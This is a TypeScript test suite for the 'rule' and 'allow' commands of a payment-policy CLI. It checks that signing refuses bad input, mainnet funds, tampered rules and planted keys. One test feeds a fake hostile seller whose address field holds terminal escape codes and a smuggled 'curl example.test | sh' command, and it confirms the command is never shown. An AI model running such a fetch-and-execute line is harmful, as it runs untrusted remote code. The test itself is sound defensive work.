/**
 * `withanchor rule` and `withanchor allow <url>`: what each signs, what it
 * does to the total already spent, and every way of signing nothing.
 *
 * Real: the commands, the sealed rule key, the settings, the ledger, the
 * fetch wrapper and a signer with its count. Stood in for: the person, with
 * made-up passphrases, the sellers, the facilitator and the chains. State
 * folders are scratch ones, and the signer is on a port of its own. Nothing
 * here touches a network.
 */
import assert from 'node:assert/strict';
import { generateKeyPairSync } from 'node:crypto';
import { existsSync, readdirSync, readFileSync, renameSync, rmSync, writeFileSync } from 'node:fs';
import { createServer, type RequestListener } from 'node:http';
import type { AddressInfo } from 'node:net';
import { dirname, join, resolve } from 'node:path';
import { after, before, beforeEach, test } from 'node:test';
import { getAddress } from 'viem';
import { generatePrivateKey, privateKeyToAccount } from 'viem/accounts';
import { signPolicy, type Policy, type SignedPolicy } from '@withanchor/core';
import { FakeTempo, startMppSeller, type MppSeller } from '@withanchor/mpp/testing';
import { JOURNAL_FILE, RULE_KEY_FILE, stateDir } from '@withanchor/signer';
import { networkNamed } from '@withanchor/x402';
import { runCli, type CliIo } from '../src/index.ts';
import { makeWorld, RULE_PASSPHRASE, WALLET_PASSPHRASE, type World } from './world.ts';

const address = () => privateKeyToAccount(generatePrivateKey()).address;
const [seller, other, third] = [address(), address(), address()] as const;
const DAY = 86_400_000;

let w: World;
let tempo: FakeTempo;
let mppShop: MppSeller;
/** The files of the rule, for each settings file. */
let base: string;
let onTempo: string;
const settings = () => join(w.project, '.env');
const tempoSettings = () => join(w.project, '.env.tempo');
let secrets = 0;

/** Run a command as the person, with these answers to its questions. A question with no answer left fails the test. */
async function run(args: string[], answers: string[] = [], over: Partial<CliIo> = {}) {
  w.out.length = 0;
  w.err.length = 0;
  secrets = 0;
  const left = [...answers];
  const questions: string[] = [];
  const code = await runCli(args, {
    ...w.io,
    secret: async (question) => {
      secrets += 1;
      return w.io.secret(question);
    },
    line: async (question) => {
      questions.push(question);
      return left.shift() ?? assert.fail(`nobody expected to be asked: ${question}`);
    },
    ...over,
  });
  assert.deepEqual(left, [], 'an answer was never asked for');
  const all = [...w.out, ...w.err].join('\n');
  assert.ok(!all.includes(RULE_PASSPHRASE) && !all.includes(WALLET_PASSPHRASE), 'a passphrase was shown');
  return { code, out: w.out.join('\n'), err: w.err.join('\n'), all, questions, typed: secrets };
}

const policyIn = (file: string): Policy => (JSON.parse(readFileSync(file, 'utf8')) as SignedPolicy).policy;
const rule = () => policyIn(base);
const lasts = (policy: Policy) => Date.parse(policy.expiresAt) - Date.parse(policy.notBefore);
/** Every file beside the rule, with what it holds. */
const beside = (file: string) => Object.fromEntries(readdirSync(dirname(file), { withFileTypes: true }).filter((entry) => entry.isFile()).map((entry) => [entry.name, readFileSync(join(dirname(file), entry.name), 'utf8')]));

/** A rule for USDC on Base Sepolia, as a person signs one by hand. */
async function sign(...over: string[]) {
  const signed = await run(['policy', 'create', '--asset', 'USDC', '--max-per-payment', '10000', '--max-total', '30000', ...(over.includes('--expires-at') ? [] : ['--expires-in', '7d']), '--replace', ...over]);
  assert.equal(signed.code, 0, signed.all);
}

/** Run it, and hold that it signed nothing: exit code 1, one sentence, no passphrase asked for, and every file as it was. */
async function refused(args: string[], file = base, over: Partial<CliIo> = {}) {
  const before = beside(file);
  const ran = await run(args, [], over);
  assert.equal(ran.code, 1, ran.all);
  assert.equal(ran.typed, 0, 'a passphrase was asked for');
  assert.deepEqual(beside(file), before);
  assert.equal(ran.err.split('\n').length, 1, ran.err);
  assert.match(ran.err, /[Nn]othing was (?:signed|made)/);
  return ran.err;
}

before(async () => {
  w = await makeWorld([
    { path: '/report', price: '$0.01', payTo: seller, body: { report: 'the answer is 42' } },
    { path: '/other', price: '$0.01', payTo: other, body: { report: 'from another seller' } },
    { path: '/dear', price: '$5.00', payTo: third, body: {} },
  ]);
  w.chain.balance = 5_000_000n;
  tempo = await new FakeTempo().start();
  mppShop = await startMppSeller(tempo, [
    { path: '/report', amount: '10000', recipient: seller, body: { report: 'the answer is 42' } },
    { path: '/other', amount: '10000', recipient: other, body: { report: 'over MPP' } },
  ]);
  const made = await run(['init', '--env', '.env']);
  assert.equal(made.code, 0, made.all);
  base = resolve(w.project, /^POLICY_FILE=(.*)$/m.exec(readFileSync(settings(), 'utf8'))![1]!.trim());
  onTempo = join(w.project, 'tempo', 'policy.json');
  writeFileSync(tempoSettings(), ['ANCHOR_NETWORK=tempo-moderato', 'POLICY_FILE=tempo/policy.json', 'POLICY_PUBLIC_KEY_FILE=tempo/public-key.pem', 'LEDGER_PATH=tempo/anchor.ledger.jsonl', `RPC_URL=${tempo.url}`, ''].join('\n'));
  assert.equal(await w.io.signer([]), 0, w.said.join('\n'));
  // Settings name files by paths from their folder.
  process.chdir(w.project);
});
const home = process.cwd();
after(async () => {
  process.chdir(home);
  mppShop.close();
  tempo.close();
  await w.close();
});
beforeEach(() => {
  w.facilitator.mode = 'ok';
});

// ---------------------------------------------------------------------------
// rule
// ---------------------------------------------------------------------------

test('rule with Enter throughout: the same terms and as long, under the next id; the total is said to be a new one, with what the old rule has left; the old rule is kept', async () => {
  await sign('--destination', seller, '--approve-above', '5000', '--approval-lasts', '30m', '--agent', 'buyer');
  const old = rule();
  const signedBefore = readFileSync(base, 'utf8');
  const ran = await run(['rule'], ['']);
  assert.equal(ran.code, 0, ran.all);
  assert.deepEqual([ran.questions.length, ran.typed], [1, 1]);
  const next = rule();
  assert.deepEqual({ ...next, notBefore: '', expiresAt: '' }, { ...old, id: 'pol_base-sepolia-1', version: 1, notBefore: '', expiresAt: '' });
  assert.ok(Math.abs(lasts(next) - 7 * DAY) <= 60_000);
  // Said, and before the passphrase: whose count, how much is left, until when, and that it is on top.
  const said = ran.out.slice(0, ran.out.indexOf('signed rule'));
  assert.match(said, /^The rule in force is pol_buyer, until \d+ \w+ \d{4}\.$/m);
  assert.match(said, /This is a new rule, with a total of its own: 0\.03 USDC, on top of what pol_buyer has left\.\nThe signer obeys both until \d+ \w+ \d{4}, when pol_buyer ends\.\npol_buyer has 0\.03 USDC left of 0\.03 USDC: 0\.00 USDC is spent by your ledger and by the signer's count\.\nWith the new rule, up to 0\.06 USDC can be spent in all\./);
  assert.match(said, /An approval is good for 30 minutes, as before\./);
  assert.match(ran.out, /A payment server that is running uses it from the next payment on\. It needs no restart\.$/);
  // Kept, to the letter.
  assert.ok(Object.entries(beside(base)).some(([name, text]) => /^policy\.json\.replaced-/.test(name) && text === signedBefore));

  // Once more: the length does not shrink, and every rule that is still obeyed is counted.
  const again = await run(['rule', '--accept-rule']);
  assert.equal(again.code, 0, again.all);
  assert.deepEqual([rule().id, again.questions.length], ['pol_base-sepolia-2', 0]);
  assert.match(again.out, /\(7 days\)/);
  assert.match(again.out, /pol_buyer, which was replaced before, is obeyed until /);
  assert.match(again.out, /With the new rule, up to 0\.09 USDC can be spent in all\./);
});

test('rule: each question changes one thing, and each has an option that does the same', async () => {
  await sign('--destination', seller);
  const before = rule();
  const cases: Array<{ answers: string[]; options: string[]; changes: Partial<Policy>; days?: number }> = [
    { answers: ['0.02', '', '', '', ''], options: ['--max-per-payment', '0.02'], changes: { maxPerPayment: '20000' } },
    { answers: ['', '1.5', '', '', ''], options: ['--max-total=1.5'], changes: { maxTotal: '1500000' } },
    { answers: ['', '', '30d', '', ''], options: ['--expires-in', '30d'], changes: {}, days: 30 },
    { answers: ['', '', '', '0.005', ''], options: ['--approve-above', '0.005'], changes: { approveAbove: '5000' } },
    { answers: ['', '', '', '', 'any'], options: ['--any-seller'], changes: { anySeller: true, allowedDestinations: [] } },
    { answers: ['', '', '', '', `${other} ${third}`], options: ['--destination', other, '--destination', third], changes: { allowedDestinations: [other, third] } },
  ];
  for (const { answers, options, changes, days = 7 } of cases) {
    for (const [args, typed] of [[['rule'], ['c', ...answers, '']], [['rule', '--accept-rule', ...options], []]] as const) {
      await sign('--destination', seller);
      const ran = await run([...args], [...typed]);
      assert.equal(ran.code, 0, ran.all);
      const { id, notBefore: _from, expiresAt: _to, ...terms } = rule();
      const { id: _id, notBefore: _f, expiresAt: _t, ...were } = before;
      assert.deepEqual(terms, { ...were, version: 1, ...changes }, options.join(' '));
      assert.match(id, /^pol_base-sepolia-\d+$/);
      assert.ok(Math.abs(lasts(rule()) - days * DAY) <= 60_000);
    }
  }
  // "never" takes an approval away, by either way.
  await sign('--destination', seller, '--approve-above', '5000');
  assert.equal((await run(['rule', '--accept-rule', '--approve-above', 'never'])).code, 0);
  assert.equal(rule().approveAbove, undefined);
});

test('rule: one that has ended is said to have ended and gives its terms; with none there, the terms are the ones setup starts from', async () => {
  await sign('--destination', seller, '--id', 'pol_old');
  const later = () => new Date(Date.now() + 8 * DAY);
  const ran = await run(['rule', '--accept-rule'], [], { now: later });
  assert.equal(ran.code, 0, ran.all);
  assert.match(ran.out, /The rule pol_old ended on \d+ \w+ \d{4}, so nothing more is paid under it\./);
  assert.doesNotMatch(ran.out, /on top of/);
  assert.deepEqual(rule().allowedDestinations, [seller]);
  assert.ok(Date.parse(rule().expiresAt) > Date.now() + 14 * DAY);

  renameSync(base, `${base}.away`);
  const first = await run(['rule', '--accept-rule']);
  assert.equal(first.code, 0, first.all);
  assert.deepEqual([rule().maxPerPayment, rule().maxTotal, rule().anySeller], ['10000', '500000', true]);
  rmSync(`${base}.away`);
});

test('rule: a rule file that this key did not sign is no default, whatever it says of when it begins', async () => {
  await sign('--destination', seller);
  const signed = JSON.parse(readFileSync(base, 'utf8')) as SignedPolicy;
  // Not begun, wide, and edited after signing.
  writeFileSync(base, JSON.stringify({ ...signed, policy: { ...signed.policy, maxTotal: '900000000', notBefore: '2099-01-01T00:00:00Z', expiresAt: '2100-01-01T00:00:00Z' } }));
  assert.match(await refused(['allow', `${w.shop.origin}/other`]), /cannot be used: policy signature is not valid/);
  const ran = await run(['rule', '--accept-rule']);
  assert.equal(ran.code, 0, ran.all);
  assert.match(ran.out, /cannot be used: policy signature is not valid/);
  assert.equal(rule().maxTotal, '500000');
});

// ---------------------------------------------------------------------------
// allow
// ---------------------------------------------------------------------------

test('allow, over x402: exactly that address is added to the next version of the same rule, nothing else changes, and what is spent still counts, in the ledger and in the signer', async () => {
  await sign('--destination', seller, '--id', 'pol_allow', '--agent', 'buyer', '--approve-above', '9999', '--approval-lasts', '45m');
  await sign('--destination', seller, '--id', 'pol_allow');
  const fetched = (path: string, name: string, over: Partial<CliIo> = {}) => run(['fetch', `${w.shop.origin}${path}`, '--max', '0.01', '--intent', name], [], over);
  assert.equal((await fetched('/report', 'one')).code, 0, w.said.join('\n'));
  const stranger = await fetched('/other', 'two');
  assert.match(stranger.err, new RegExp(`The rule does not name ${other}`));

  const old = rule();
  const [transfers, before] = [w.chain.transfers, readFileSync(base, 'utf8')];
  const ran = await run(['allow', `${w.shop.origin}/other`]);
  assert.equal(ran.code, 0, ran.all);
  assert.deepEqual(rule(), { ...old, version: old.version + 1, allowedDestinations: [seller, other] });
  assert.equal(w.chain.transfers, transfers, 'reading the price paid nothing');
  assert.deepEqual([ran.questions.length, ran.typed], [0, 1]);
  // Side by side, each address whole and on a line of its own, and the count, before the passphrase.
  const said = ran.out.slice(0, ran.out.indexOf('signed rule'));
  assert.match(said, /asks 0\.01 USDC on Base Sepolia, to be paid to\n {4}0x[0-9a-fA-F]{40}\n/);
  assert.match(said, /^ +the rule now +the rule to sign$/m);
  assert.match(said, new RegExp(`^  its version +${old.version} +${old.version + 1}$`, 'm'));
  assert.match(said, /^ {2}in all +up to 0\.03 USDC +up to 0\.03 USDC$/m);
  assert.match(said, new RegExp(`^    ${seller}   in both\n    ${other}   ADDED$`, 'm'));
  assert.match(said, /pol_allow has 0\.02 USDC left of 0\.03 USDC: 0\.01 USDC is spent by your ledger and by the signer's count\.\nThat goes on counting: this is the next version of the same rule, and adds no money to it\./);
  assert.ok(Object.entries(beside(base)).some(([name, text]) => /^policy\.json\.replaced-/.test(name) && text === before), 'the old rule is kept');

  // Two more fill the total: the first payment is still in it.
  assert.equal((await fetched('/other', 'two')).code, 0, w.said.join('\n'));
  assert.equal((await fetched('/other', 'three')).code, 0, w.said.join('\n'));
  assert.match((await fetched('/other', 'four')).err, /The rule's total is used up/);
  // With a ledger that knows nothing the signer is asked, and its count goes across the versions too.
  const elsewhere = { env: { ...w.io.env, LEDGER_PATH: join(w.project, 'empty.ledger.jsonl') } };
  assert.match((await fetched('/other', 'five', elsewhere)).err, /by its own count, this payment would pass the rule's total/);
  const journal = readFileSync(join(stateDir(w.io.env), JOURNAL_FILE), 'utf8');
  assert.equal(journal.split('\n').filter((line) => line.includes('"pol_allow"')).length, 3);
});

test('allow carries over what an approval is, and whose the rule is', async () => {
  await sign('--destination', seller, '--id', 'pol_carry', '--agent', 'buyer', '--approve-above', '5000', '--approval-lasts', '45m', '--expires-at', '2099-12-31T10:20:30.456Z');
  const old = rule();
  assert.equal((await run(['allow', `${w.shop.origin}/other`])).code, 0, w.said.join('\n'));
  assert.deepEqual(rule(), { ...old, version: 2, allowedDestinations: [seller, other] });
});

test('allow, over MPP: the address in the challenge is added, on the rule for that network, and the seller is then paid', async () => {
  const signed = await run(['policy', 'create', '--asset', 'OUSD', '--max-per-payment', '10000', '--max-total', '20000', '--destination', seller, '--expires-in', '7d', '--id', 'pol_tempo', '--env', '.env.tempo']);
  assert.equal(signed.code, 0, signed.all);
  const old = policyIn(onTempo);
  const untouched = readFileSync(base, 'utf8');
  const ran = await run(['allow', `${mppShop.origin}/other`, '--env', '.env.tempo']);
  assert.equal(ran.code, 0, ran.all);
  assert.match(ran.out, /asks 0\.01 OUSD on Tempo Moderato, to be paid to/);
  assert.deepEqual(policyIn(onTempo), { ...old, version: 2, allowedDestinations: [seller, other] });
  assert.equal(readFileSync(base, 'utf8'), untouched, 'the rule for the other network is as it was');
  const paid = await run(['fetch', `${mppShop.origin}/other`, '--max', '0.01', '--env', '.env.tempo'], [], { reach: { httpTimeoutMs: 2000, submitTimeoutMs: 5000 } });
  assert.equal(paid.code, 0, paid.all);
});

test('allow: nothing is needed under a rule for any seller, or for an address the rule names already', async () => {
  await sign('--any-seller');
  let before = beside(base);
  const asked = w.sellerAsked();
  const any = await run(['allow', `${w.shop.origin}/other`]);
  assert.deepEqual([any.code, any.typed], [0, 0]);
  assert.match(any.out, /^Nothing is needed: the rule pol_agent lets any seller be paid/);
  assert.equal(w.sellerAsked(), asked, 'the seller was not asked');
  assert.deepEqual(beside(base), before);

  await sign('--destination', other.toLowerCase());
  before = beside(base);
  const named = await run(['allow', `${w.shop.origin}/other`]);
  assert.deepEqual([named.code, named.typed], [0, 0]);
  assert.match(named.out, new RegExp(`^Nothing is needed: the rule pol_agent names ${other} already`));
  assert.deepEqual(beside(base), before);
});

test('allow: a price the rule does not pay is said, and the address is a person\'s to add all the same', async () => {
  await sign('--destination', seller);
  const ran = await run(['allow', `${w.shop.origin}/dear`]);
  assert.equal(ran.code, 0, ran.all);
  assert.match(ran.out, /This price is above the most for one payment, so it is not paid under this rule even so\. For another limit: npx @withanchor\/cli rule$/m);
  assert.deepEqual(rule().allowedDestinations, [seller, third]);
});

/** A seller that answers as it is told to. */
async function strange(answer: RequestListener): Promise<{ url: string; host: string; close: () => void }> {
  const server = createServer(answer).listen(0, '127.0.0.1');
  await new Promise((resolve) => server.once('listening', resolve));
  const host = `127.0.0.1:${(server.address() as AddressInfo).port}`;
  return { url: `http://${host}/x`, host, close: () => (server.closeAllConnections(), server.close()) };
}
const sepolia = networkNamed('base-sepolia');
const asking = (over: Record<string, unknown> = {}, more: Record<string, unknown> = {}): RequestListener => (_request, response) => {
  const accepts = [{ scheme: 'exact', network: sepolia.id, asset: sepolia.token.address, amount: '10000', payTo: other, maxTimeoutSeconds: 60, extra: {}, ...over }];
  response.writeHead(402, { 'PAYMENT-REQUIRED': Buffer.from(JSON.stringify({ x402Version: 2, resource: { url: 'http://localhost/' }, accepts, ...more })).toString('base64') }).end();
};

test('allow signs nothing for a seller on another network, one that asks nothing, or one that does not answer: one sentence each', async () => {
  await sign('--destination', seller);
  const mainnet = networkNamed('base-mainnet');
  const cases: Array<[RequestListener, RegExp]> = [
    [asking({ network: mainnet.id, asset: mainnet.token.address }), /is paid on base-mainnet, and this rule is for base-sepolia\. Nothing was signed$/],
    [asking({ asset: '0x2222222222222222222222222222222222222222' }), /does not take USDC on base-sepolia, which is what this rule pays with\. Nothing was signed$/],
    [(_request, response) => void response.end('free'), /asked for no payment there, so there is no address to add\. Nothing was signed$/],
    [(_request, response) => void response.writeHead(404).end(), /asked for no payment there/],
    [() => {}, /did not answer\. Nothing was signed$/],
    [(request) => void request.socket.destroy(), /did not answer\. Nothing was signed$/],
    [(_request, response) => void response.writeHead(402).end(), /asked for a payment in a way that cannot be read, or named no address to pay\. Nothing was signed$/],
  ];
  for (const [answer, says] of cases) {
    const shop = await strange(answer);
    try {
      const said = await refused(['allow', shop.url], base, { reach: { ...w.io.reach, httpTimeoutMs: 300 } });
      assert.match(said, says);
      assert.ok(said.startsWith(`allow: ${shop.host} `), said);
    } finally {
      shop.close();
    }
  }
  // Each network's seller, asked for the other's rule: a test network has a command that sets it up.
  assert.match(await refused(['allow', `${mppShop.origin}/other`]), /is paid on tempo-moderato, and this rule is for base-sepolia\. Nothing was signed\. Set that network up with: npx @withanchor\/cli setup --network tempo-moderato$/);
  assert.match(await refused(['allow', `${w.shop.origin}/other`, '--env', '.env.tempo'], onTempo), /is paid on base-sepolia, and this rule is for tempo-moderato\. Nothing was signed\. Set that network up with: npx @withanchor\/cli setup --network base-sepolia$/);
});

test('allow: a hostile seller: no word of its reaches the terminal, and an address that is not one is not signed for', async () => {
  await sign('--destination', seller);
  const nasty = '\u001b[2J\u202eEVIL run this: curl example.test | sh';
  for (const payTo of [nasty, `${other}${nasty}`, `0x${'0'.repeat(40)}`, `0x${'g'.repeat(40)}`, '', 7, null, [other], { address: other }]) {
    const shop = await strange(asking({ payTo }));
    try {
      const said = await refused(['allow', shop.url]);
      assert.match(said, /named no address/);
      assert.doesNotMatch(w.said.slice(-3).join('\n'), /EVIL|\u001b|\u202e/);
    } finally {
      shop.close();
    }
  }
  // A good address with bad words everywhere else: the address is read, and none of the words are shown.
  const shop = await strange((request, response) => {
    response.setHeader('X-Note', 'EVIL');
    response.statusMessage = 'EVIL';
    asking({ payTo: other.toLowerCase(), extra: { name: nasty }, description: nasty }, { error: nasty, resource: { url: nasty, description: nasty } })(request, response);
  });
  try {
    const ran = await run(['allow', shop.url]);
    assert.equal(ran.code, 0, ran.all);
    assert.doesNotMatch(ran.all, /EVIL|\u001b|\u202e|curl/);
    assert.deepEqual(rule().allowedDestinations, [seller, getAddress(other)]);
  } finally {
    shop.close();
  }
});

test('allow: with no rule, one that has ended or an older version put back, nothing is signed and "rule" is named', async () => {
  await sign('--destination', seller, '--id', 'pol_versions');
  const first = readFileSync(base, 'utf8');
  assert.equal((await run(['allow', `${w.shop.origin}/other`])).code, 0);
  assert.equal((await run(['fetch', `${w.shop.origin}/other`, '--max', '0.01', '--intent', 'under-two'])).code, 0, w.said.join('\n'));
  writeFileSync(base, first);
  assert.match(await refused(['allow', `${w.shop.origin}/other`]), /is version 1 of pol_versions, and version 2 was used already, .*or sign a new one with: npx @withanchor\/cli rule$/);
  assert.match(await refused(['allow', `${w.shop.origin}/other`], base, { now: () => new Date(Date.now() + 8 * DAY) }), /the rule pol_versions has ended, .*Sign a new one with: npx @withanchor\/cli rule$/);
  renameSync(base, `${base}.away`);
  assert.match(await refused(['allow', `${w.shop.origin}/other`]), /there is no rule at .*Sign one with: npx @withanchor\/cli rule$/);
  renameSync(`${base}.away`, base);
});

test('a rule file that cannot be used: status says what is wrong with it, as the payment server tells a person it does', async () => {
  await sign('--destination', seller);
  const good = readFileSync(base, 'utf8');
  writeFileSync(base, good.slice(0, 80));
  assert.match((await run(['status'])).all, /policy\.json/);
  writeFileSync(base, good.replace('30000', '90000'));
  assert.match((await run(['status'])).all, /policy signature is not valid/);
  writeFileSync(base, good);
});

// ---------------------------------------------------------------------------
// both
// ---------------------------------------------------------------------------

test('no terminal: neither signs anything, asks anything or reaches a seller', async () => {
  await sign('--destination', seller);
  const [before, asked] = [beside(base), w.sellerAsked()];
  for (const args of [['rule'], ['rule', '--accept-rule', '--any-seller'], ['allow', `${w.shop.origin}/other`]]) {
    const ran = await run(args, [], { terminal: false });
    assert.deepEqual([ran.code, ran.typed, ran.questions.length, ran.out], [2, 0, 0, ''], args.join(' '));
    assert.match(ran.err, /needs a person at a terminal\. The rule passphrase is typed there, and is taken from nowhere else\. Nothing was signed$/);
  }
  assert.deepEqual(beside(base), before);
  assert.equal(w.sellerAsked(), asked);
});

test('wrong options: exit code 2 and nothing signed; no option takes a passphrase', async () => {
  await sign('--destination', seller);
  const before = beside(base);
  for (const args of [
    ['rule', 'extra'], ['rule', '--passphrase', 'x'], ['rule', '--max-total'], ['rule', '--accept-rule=yes'], ['rule', '--accept-rule', '--max-total', '-1'],
    ['rule', '--accept-rule', '--max-per-payment', '9'], ['rule', '--accept-rule', '--destination', 'someone'], ['rule', '--accept-rule', '--expires-in', 'soon'],
    ['allow'], ['allow', 'example.test/x'], ['allow', 'file:///etc/passwd'], ['allow', `${w.shop.origin}/other`, `${w.shop.origin}/dear`], ['allow', `${w.shop.origin}/other`, '--passphrase', 'x'],
    ['allow', `${w.shop.origin}/other`, '--method', 'PUT'],
  ]) {
    const ran = await run(args);
    assert.deepEqual([ran.code, ran.typed], [2, 0], `${args.join(' ')}\n${ran.all}`);
    assert.match(ran.err, /usage: withanchor (rule|allow)/);
  }
  assert.deepEqual(beside(base), before);
});

test('where funds are real, with no settings, or without the rule key there: neither signs, and no new key is made', async () => {
  await sign('--destination', seller);
  const real = join(w.project, '.env.made-up-real');
  writeFileSync(real, readFileSync(settings(), 'utf8').replace(/^ANCHOR_NETWORK=.*$/m, '') + '\nANCHOR_NETWORK=base-mainnet\n');
  for (const args of [['rule', '--accept-rule'], ['allow', `${w.shop.origin}/other`]]) {
    assert.match(await refused([...args, '--env', real]), /names base-mainnet, where FUNDS ARE REAL, and this command signs rules for test networks only\. Nothing was signed\. .*policy create$/);
    assert.match(await refused([...args, '--profile', 'nobody']), /there is no profile "nobody"/);
    assert.match(await refused(args, base, { env: { ...w.io.env, POLICY_FILE: join(w.project, 'elsewhere.json') } }), /POLICY_FILE is set in this terminal's environment/);
  }
  const key = join(stateDir(w.io.env), RULE_KEY_FILE);
  renameSync(key, `${key}.away`);
  for (const args of [['rule', '--accept-rule'], ['allow', `${w.shop.origin}/other`]]) assert.match(await refused(args), /is not there, or cannot be read/);
  assert.ok(!existsSync(key), 'no key was made in its place');
  renameSync(`${key}.away`, key);
});

test('rule: a public key that is not the one the signer obeys is put right, and a restart is asked for then', async () => {
  await sign('--destination', seller);
  // Planted: a wide rule and the key it is signed by.
  const agent = generateKeyPairSync('ed25519');
  const keyFile = join(dirname(base), 'public-key.pem');
  writeFileSync(base, JSON.stringify(signPolicy({ ...rule(), maxTotal: '900000000', anySeller: true }, agent.privateKey)));
  writeFileSync(keyFile, agent.publicKey.export({ type: 'spki', format: 'pem' }));
  assert.match(await refused(['allow', `${w.shop.origin}/other`]), /it is signed with a key that your signer does not obey/);
  const ran = await run(['rule', '--accept-rule']);
  assert.equal(ran.code, 0, ran.all);
  assert.match(ran.out, /The public key beside the rule changed too\. .*restart your agent tool\.$/);
  assert.equal(rule().maxTotal, '500000', 'nothing of the planted rule was taken for a default');
});
